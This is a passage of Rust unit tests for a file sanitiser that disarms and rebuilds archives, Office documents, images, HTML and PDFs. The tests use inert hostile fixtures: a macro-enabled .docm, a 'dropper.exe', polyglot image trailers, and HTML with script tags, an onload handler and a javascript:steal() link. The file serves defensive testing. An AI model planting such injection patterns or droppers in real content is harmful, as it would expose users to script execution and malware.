        let accepts_re = Regex::new(&svc.spec().accepts).unwrap();
        assert!(accepts_re.is_match("image/jpeg"));
        assert!(accepts_re.is_match("image/png"));
        let req = make_request(
            "photo.jpg",
            dirty_jpg,
            Arc::new(NoopListLookup),
            Arc::new(DefaultSignatureProvider),
            false,
        );
        let svc_out = svc.execute(&req).await.unwrap();
        assert_eq!(svc_out.extracted.len(), 1);
        assert!(svc_out.extracted[0].is_supplementary);
        assert_eq!(svc_out.extracted[0].name, "sanitized_photo.jpg");
    }

    #[test]
    fn cdr_recursive_archive_sanitises_docm_jpeg_html_and_emits_xml_report() {
        use gantry_models::{CdrOutcome, CdrPolicy};
        use std::io::Read as _;

        let docm = make_malicious_docm_with_metadata();
        let dirty_jpg = make_dirty_jpeg(true, true, b"HIDDEN_TRAILER");
        let evil_html = br#"<!DOCTYPE html><html><body onload="pwn()"><h1>Hello</h1><script>alert(1)</script><a href="javascript:steal()">Link</a></body></html>"#;

        let bundle_zip = make_zip(&[
            ("docs/invoice.docm", &docm),
            ("images/photo.jpg", &dirty_jpg),
            ("web/landing.html", evil_html),
        ]);

        let (report, clean_zip_opt) = protect_bytes(
            &bundle_zip,
            "archive/zip",
            "bundle.zip",
            &CdrPolicy::preset_default(),
        );
        assert_eq!(report.engine, "archive-cdr");
        assert_eq!(report.outcome, CdrOutcome::Sanitised);
        assert_eq!(report.archive_members.len(), 3);
        assert!(report
            .archive_members
            .iter()
            .all(|m| m.outcome == CdrOutcome::Sanitised && m.sanitised_count >= 1));

        let clean_zip_bytes = clean_zip_opt.expect("reconstructed clean ZIP");
        let mut clean_zip = zip::ZipArchive::new(Cursor::new(&clean_zip_bytes))
            .expect("output must be a valid ZIP archive");
        // 3 rebuilt files + manifest.json
        assert_eq!(clean_zip.len(), 4);
        assert!(clean_zip.by_name("manifest.json").is_ok());

        // 1. Inner .docm was renamed to .docx and stripped of VBA + scrubbed metadata
        let mut inner_docx = Vec::new();
        clean_zip
            .by_name("docs/invoice.docx")
            .expect("docs/invoice.docm should be renamed to docs/invoice.docx")
            .read_to_end(&mut inner_docx)
            .unwrap();
        let mut docx_zip = zip::ZipArchive::new(Cursor::new(&inner_docx)).unwrap();
        let docx_names: Vec<String> = (0..docx_zip.len())
            .map(|i| docx_zip.by_index(i).unwrap().name().unwrap().to_string())
            .collect();
        assert!(!docx_names.iter().any(|n| n.contains("vbaProject")));
        let mut inner_core = String::new();
        docx_zip
            .by_name("docProps/core.xml")
            .unwrap()
            .read_to_string(&mut inner_core)
            .unwrap();
        assert!(!inner_core.contains("Alice SecretAuthor"));

        // 2. Inner JPEG was stripped of EXIF, COM, and trailing polyglot
        let mut inner_jpg = Vec::new();
        clean_zip
            .by_name("images/photo.jpg")
            .unwrap()
            .read_to_end(&mut inner_jpg)
            .unwrap();
        assert!(inner_jpg.starts_with(&[0xFF, 0xD8, 0xFF, 0xE0]));
        assert!(inner_jpg.ends_with(&[0xFF, 0xD9]));
        assert!(!inner_jpg.windows(4).any(|w| w == b"Exif"));
        assert!(!inner_jpg.windows(6).any(|w| w == b"HIDDEN"));

        // 3. Inner HTML was stripped of script, onload, and javascript: URI
        let mut inner_html = String::new();
        clean_zip
            .by_name("web/landing.html")
            .unwrap()
            .read_to_string(&mut inner_html)
            .unwrap();
        assert!(inner_html.contains("Hello"));
        assert!(!inner_html.to_ascii_lowercase().contains("<script"));
        assert!(!inner_html.to_ascii_lowercase().contains("onload="));
        assert!(!inner_html.to_ascii_lowercase().contains("javascript:"));

        // 4. Glasswall-style XML report check
        let xml = report.to_xml();
        assert!(xml.contains("<AnalysisReport "));
        assert!(xml.contains("<DocumentSummary>"));
        assert!(xml.contains("<Outcome>sanitised</Outcome>"));
        assert!(xml.contains("<SanitisationItems "));
        assert!(xml.contains("<ArchiveMembers count=\"3\">"));
        assert!(xml.contains("path=\"docs/invoice.docm\""));
        assert!(xml.contains("path=\"images/photo.jpg\""));
        assert!(xml.contains("path=\"web/landing.html\""));
        assert!(xml.contains("</AnalysisReport>"));

        // 5. Strict policy blocks the whole archive when inner members are disallowed
        let (strict_rep, strict_bytes) = protect_bytes(
            &bundle_zip,
            "archive/zip",
            "bundle.zip",
            &CdrPolicy::preset_strict(),
        );
        assert_eq!(strict_rep.outcome, CdrOutcome::Disallowed);
        assert!(strict_bytes.is_none());
        assert!(strict_rep
            .issue_items
            .iter()
            .any(|i| i.code == "ARCH-DISALLOWED"));
    }

    #[test]
    fn cdr_archive_strips_executables_drops_disallowed_members_and_recurses_nested_zips() {
        use gantry_models::{CdrOutcome, CdrPolicy, PolicyAction};
        use std::io::Read as _;

        let pe = make_rich_pe32();
        let dirty_png = make_dirty_png(true, false, b"PNG_TRAILER");
        let nested_zip = make_zip(&[("nested/icon.png", &dirty_png)]);
        let docm = make_malicious_docm_with_metadata();

        let outer_zip = make_zip(&[
            ("readme.txt", b"safe plain text"),
            ("dropper.exe", &pe),
            ("nested.zip", &nested_zip),
            ("macro.docm", &docm),
        ]);

        // Custom policy: disallow macros, drop disallowed members & strip executables, keep rest
        let mut policy = CdrPolicy::preset_default();
        policy.name = "drop-disallowed".to_string();
        policy.ooxml.macros = PolicyAction::Disallow;
        policy.archive.on_disallowed_member = PolicyAction::Sanitise;
        policy.archive.strip_executables = PolicyAction::Sanitise;

        let (rep, out_opt) = protect_bytes(&outer_zip, "archive/zip", "outer.zip", &policy);
        assert_eq!(rep.outcome, CdrOutcome::Sanitised);
        assert!(rep.sanitisation_items.iter().any(|i| i.code == "ARCH-EXEC"));
        assert!(rep
            .sanitisation_items
            .iter()
            .any(|i| i.code == "ARCH-MEMBER-DROPPED"));
        // Nested PNG inside nested.zip was also recursively sanitised!
        assert!(rep
            .archive_members
            .iter()
            .any(|m| m.path == "nested.zip/nested/icon.png" && m.outcome == CdrOutcome::Sanitised));

        let out_bytes = out_opt.expect("rebuilt outer zip");
        let mut z = zip::ZipArchive::new(Cursor::new(&out_bytes)).unwrap();
        let names: Vec<String> = (0..z.len())
            .map(|i| z.by_index(i).unwrap().name().unwrap().to_string())
            .collect();
        assert!(names.contains(&"readme.txt".to_string()));
        assert!(names.contains(&"nested.zip".to_string()));
        assert!(!names.contains(&"dropper.exe".to_string()));
        assert!(!names.contains(&"macro.docm".to_string()));

        // Verify inner nested.zip contains cleaned PNG without tEXt or trailer
        let mut nested_out = Vec::new();
        z.by_name("nested.zip")
            .unwrap()
            .read_to_end(&mut nested_out)
            .unwrap();
        let mut nz = zip::ZipArchive::new(Cursor::new(&nested_out)).unwrap();
        let mut clean_png = Vec::new();
        nz.by_name("nested/icon.png")
            .unwrap()
            .read_to_end(&mut clean_png)
            .unwrap();
        assert!(!clean_png.windows(4).any(|w| w == b"tEXt"));
        assert!(!clean_png.windows(11).any(|w| w == b"PNG_TRAILER"));
    }

    /// Benign multi-page document: internal page links, document metadata and a
    /// high-entropy image stream - the shape of the GRiCk client playbook that was
    /// scored `highly_malicious` by stacked CHAR-1 + CDR-2 heuristics.
    fn benign_linked_pdf_with_image() -> Vec<u8> {
        use lopdf::dictionary;
        let mut doc = lopdf::Document::with_version("1.7");
        let pages_id = doc.new_object_id();
        // Noisy pixels make a real, high-entropy JPEG so CDR decodes it and goes on to
        // sanitise the document's links instead of rejecting the image.
        let mut img = image::RgbImage::new(128, 128);
        let mut x: u32 = 0x1234_5678;
        for px in img.pixels_mut() {
            x ^= x << 13;
            x ^= x >> 17;
            x ^= x << 5;
            *px = image::Rgb([(x >> 24) as u8, (x >> 16) as u8, (x >> 8) as u8]);
        }
        let mut noise = std::io::Cursor::new(Vec::new());
        img.write_to(&mut noise, image::ImageFormat::Jpeg).unwrap();
        let noise = noise.into_inner();
        let image = doc.add_object(lopdf::Stream::new(
            dictionary! {
                "Type" => "XObject", "Subtype" => "Image", "Width" => 128, "Height" => 128,
                "ColorSpace" => "DeviceRGB", "BitsPerComponent" => 8, "Filter" => "DCTDecode",
            },
            noise,
        ));
        let mut kids = Vec::new();
        let mut page_ids = Vec::new();
        for _ in 0..2 {
            let content = doc.add_object(lopdf::Stream::new(
                lopdf::Dictionary::new(),
                b"q 128 0 0 128 0 0 cm /Im0 Do Q".to_vec(),
            ));
            let id = doc.add_object(dictionary! {
                "Type" => "Page", "Parent" => pages_id, "Contents" => content,
                "MediaBox" => vec![0.into(), 0.into(), 612.into(), 792.into()],
                "Resources" => dictionary! { "XObject" => dictionary! { "Im0" => image } },
            });
            kids.push(id.into());
            page_ids.push(id);
        }
        let link = doc.add_object(dictionary! {
            "Type" => "Annot", "Subtype" => "Link",
            "Rect" => vec![0.into(), 0.into(), 100.into(), 20.into()],
            "Dest" => vec![page_ids[1].into(), "Fit".into()],
        });
        if let Ok(lopdf::Object::Dictionary(p)) = doc.get_object_mut(page_ids[0]) {
            p.set("Annots", vec![link.into()]);
        }
        doc.objects.insert(
            pages_id,
            lopdf::Object::Dictionary(dictionary! {
                "Type" => "Pages", "Kids" => kids, "Count" => 2,
            }),
        );
        let catalog = doc.add_object(dictionary! { "Type" => "Catalog", "Pages" => pages_id });
        let info = doc.add_object(dictionary! {
            "Title" => lopdf::Object::string_literal("Client Demo Playbook"),
            "Producer" => lopdf::Object::string_literal("Typst 0.13"),
        });
        doc.trailer.set("Root", catalog);
        doc.trailer.set("Info", info);
        let mut out = Vec::new();
        doc.save_to(&mut out).unwrap();
        out
    }

    #[tokio::test]
    async fn benign_image_pdf_is_not_scored_by_entropy_or_cdr_hygiene() {
        let pdf = benign_linked_pdf_with_image();
        let req = make_request(
            "GRiCk-Client-Demo-Playbook.pdf",
            pdf,
            Arc::new(NoopListLookup),
            Arc::new(DefaultSignatureProvider),
            false,
        );
        assert_eq!(req.file_info.file_type, "document/pdf");

        let ch = CharacterizeService::new().execute(&req).await.unwrap();
        assert_eq!(ch.total_score(), 0, "CHAR-1 must not fire on PDFs");

        let cdr = CdrSanitizerService::new().execute(&req).await.unwrap();
        // The rebuild must succeed (supplementary clean PDF) and must have processed the
        // internal link, so a rejected document cannot satisfy the zero-score assertion.
        assert_eq!(
            cdr.extracted.len(),
            1,
            "expected a sanitised supplementary PDF"
        );
        assert!(cdr.extracted[0].is_supplementary);
        let report = disarm_bytes(&benign_linked_pdf_with_image(), "document/pdf", "p.pdf");
        assert!(
            report.disarmed_items.iter().any(|i| i.code == "PDF-GOTO"),
            "fixture must exercise internal-link sanitisation: {:?}",
            report.disarmed_items
        );
        let heur: Vec<_> = cdr
            .sections
            .iter()
            .filter_map(|s| s.heuristic.as_ref().map(|h| h.heur_id.clone()))
            .collect();
        assert_eq!(cdr.total_score(), 0, "unexpected CDR heuristics {heur:?}");
        // The sanitization table still records what was rebuilt.
        assert!(cdr
            .sections
            .iter()
            .any(|s| s.title_text.starts_with("CDR Sanitization Report")));
    }
}
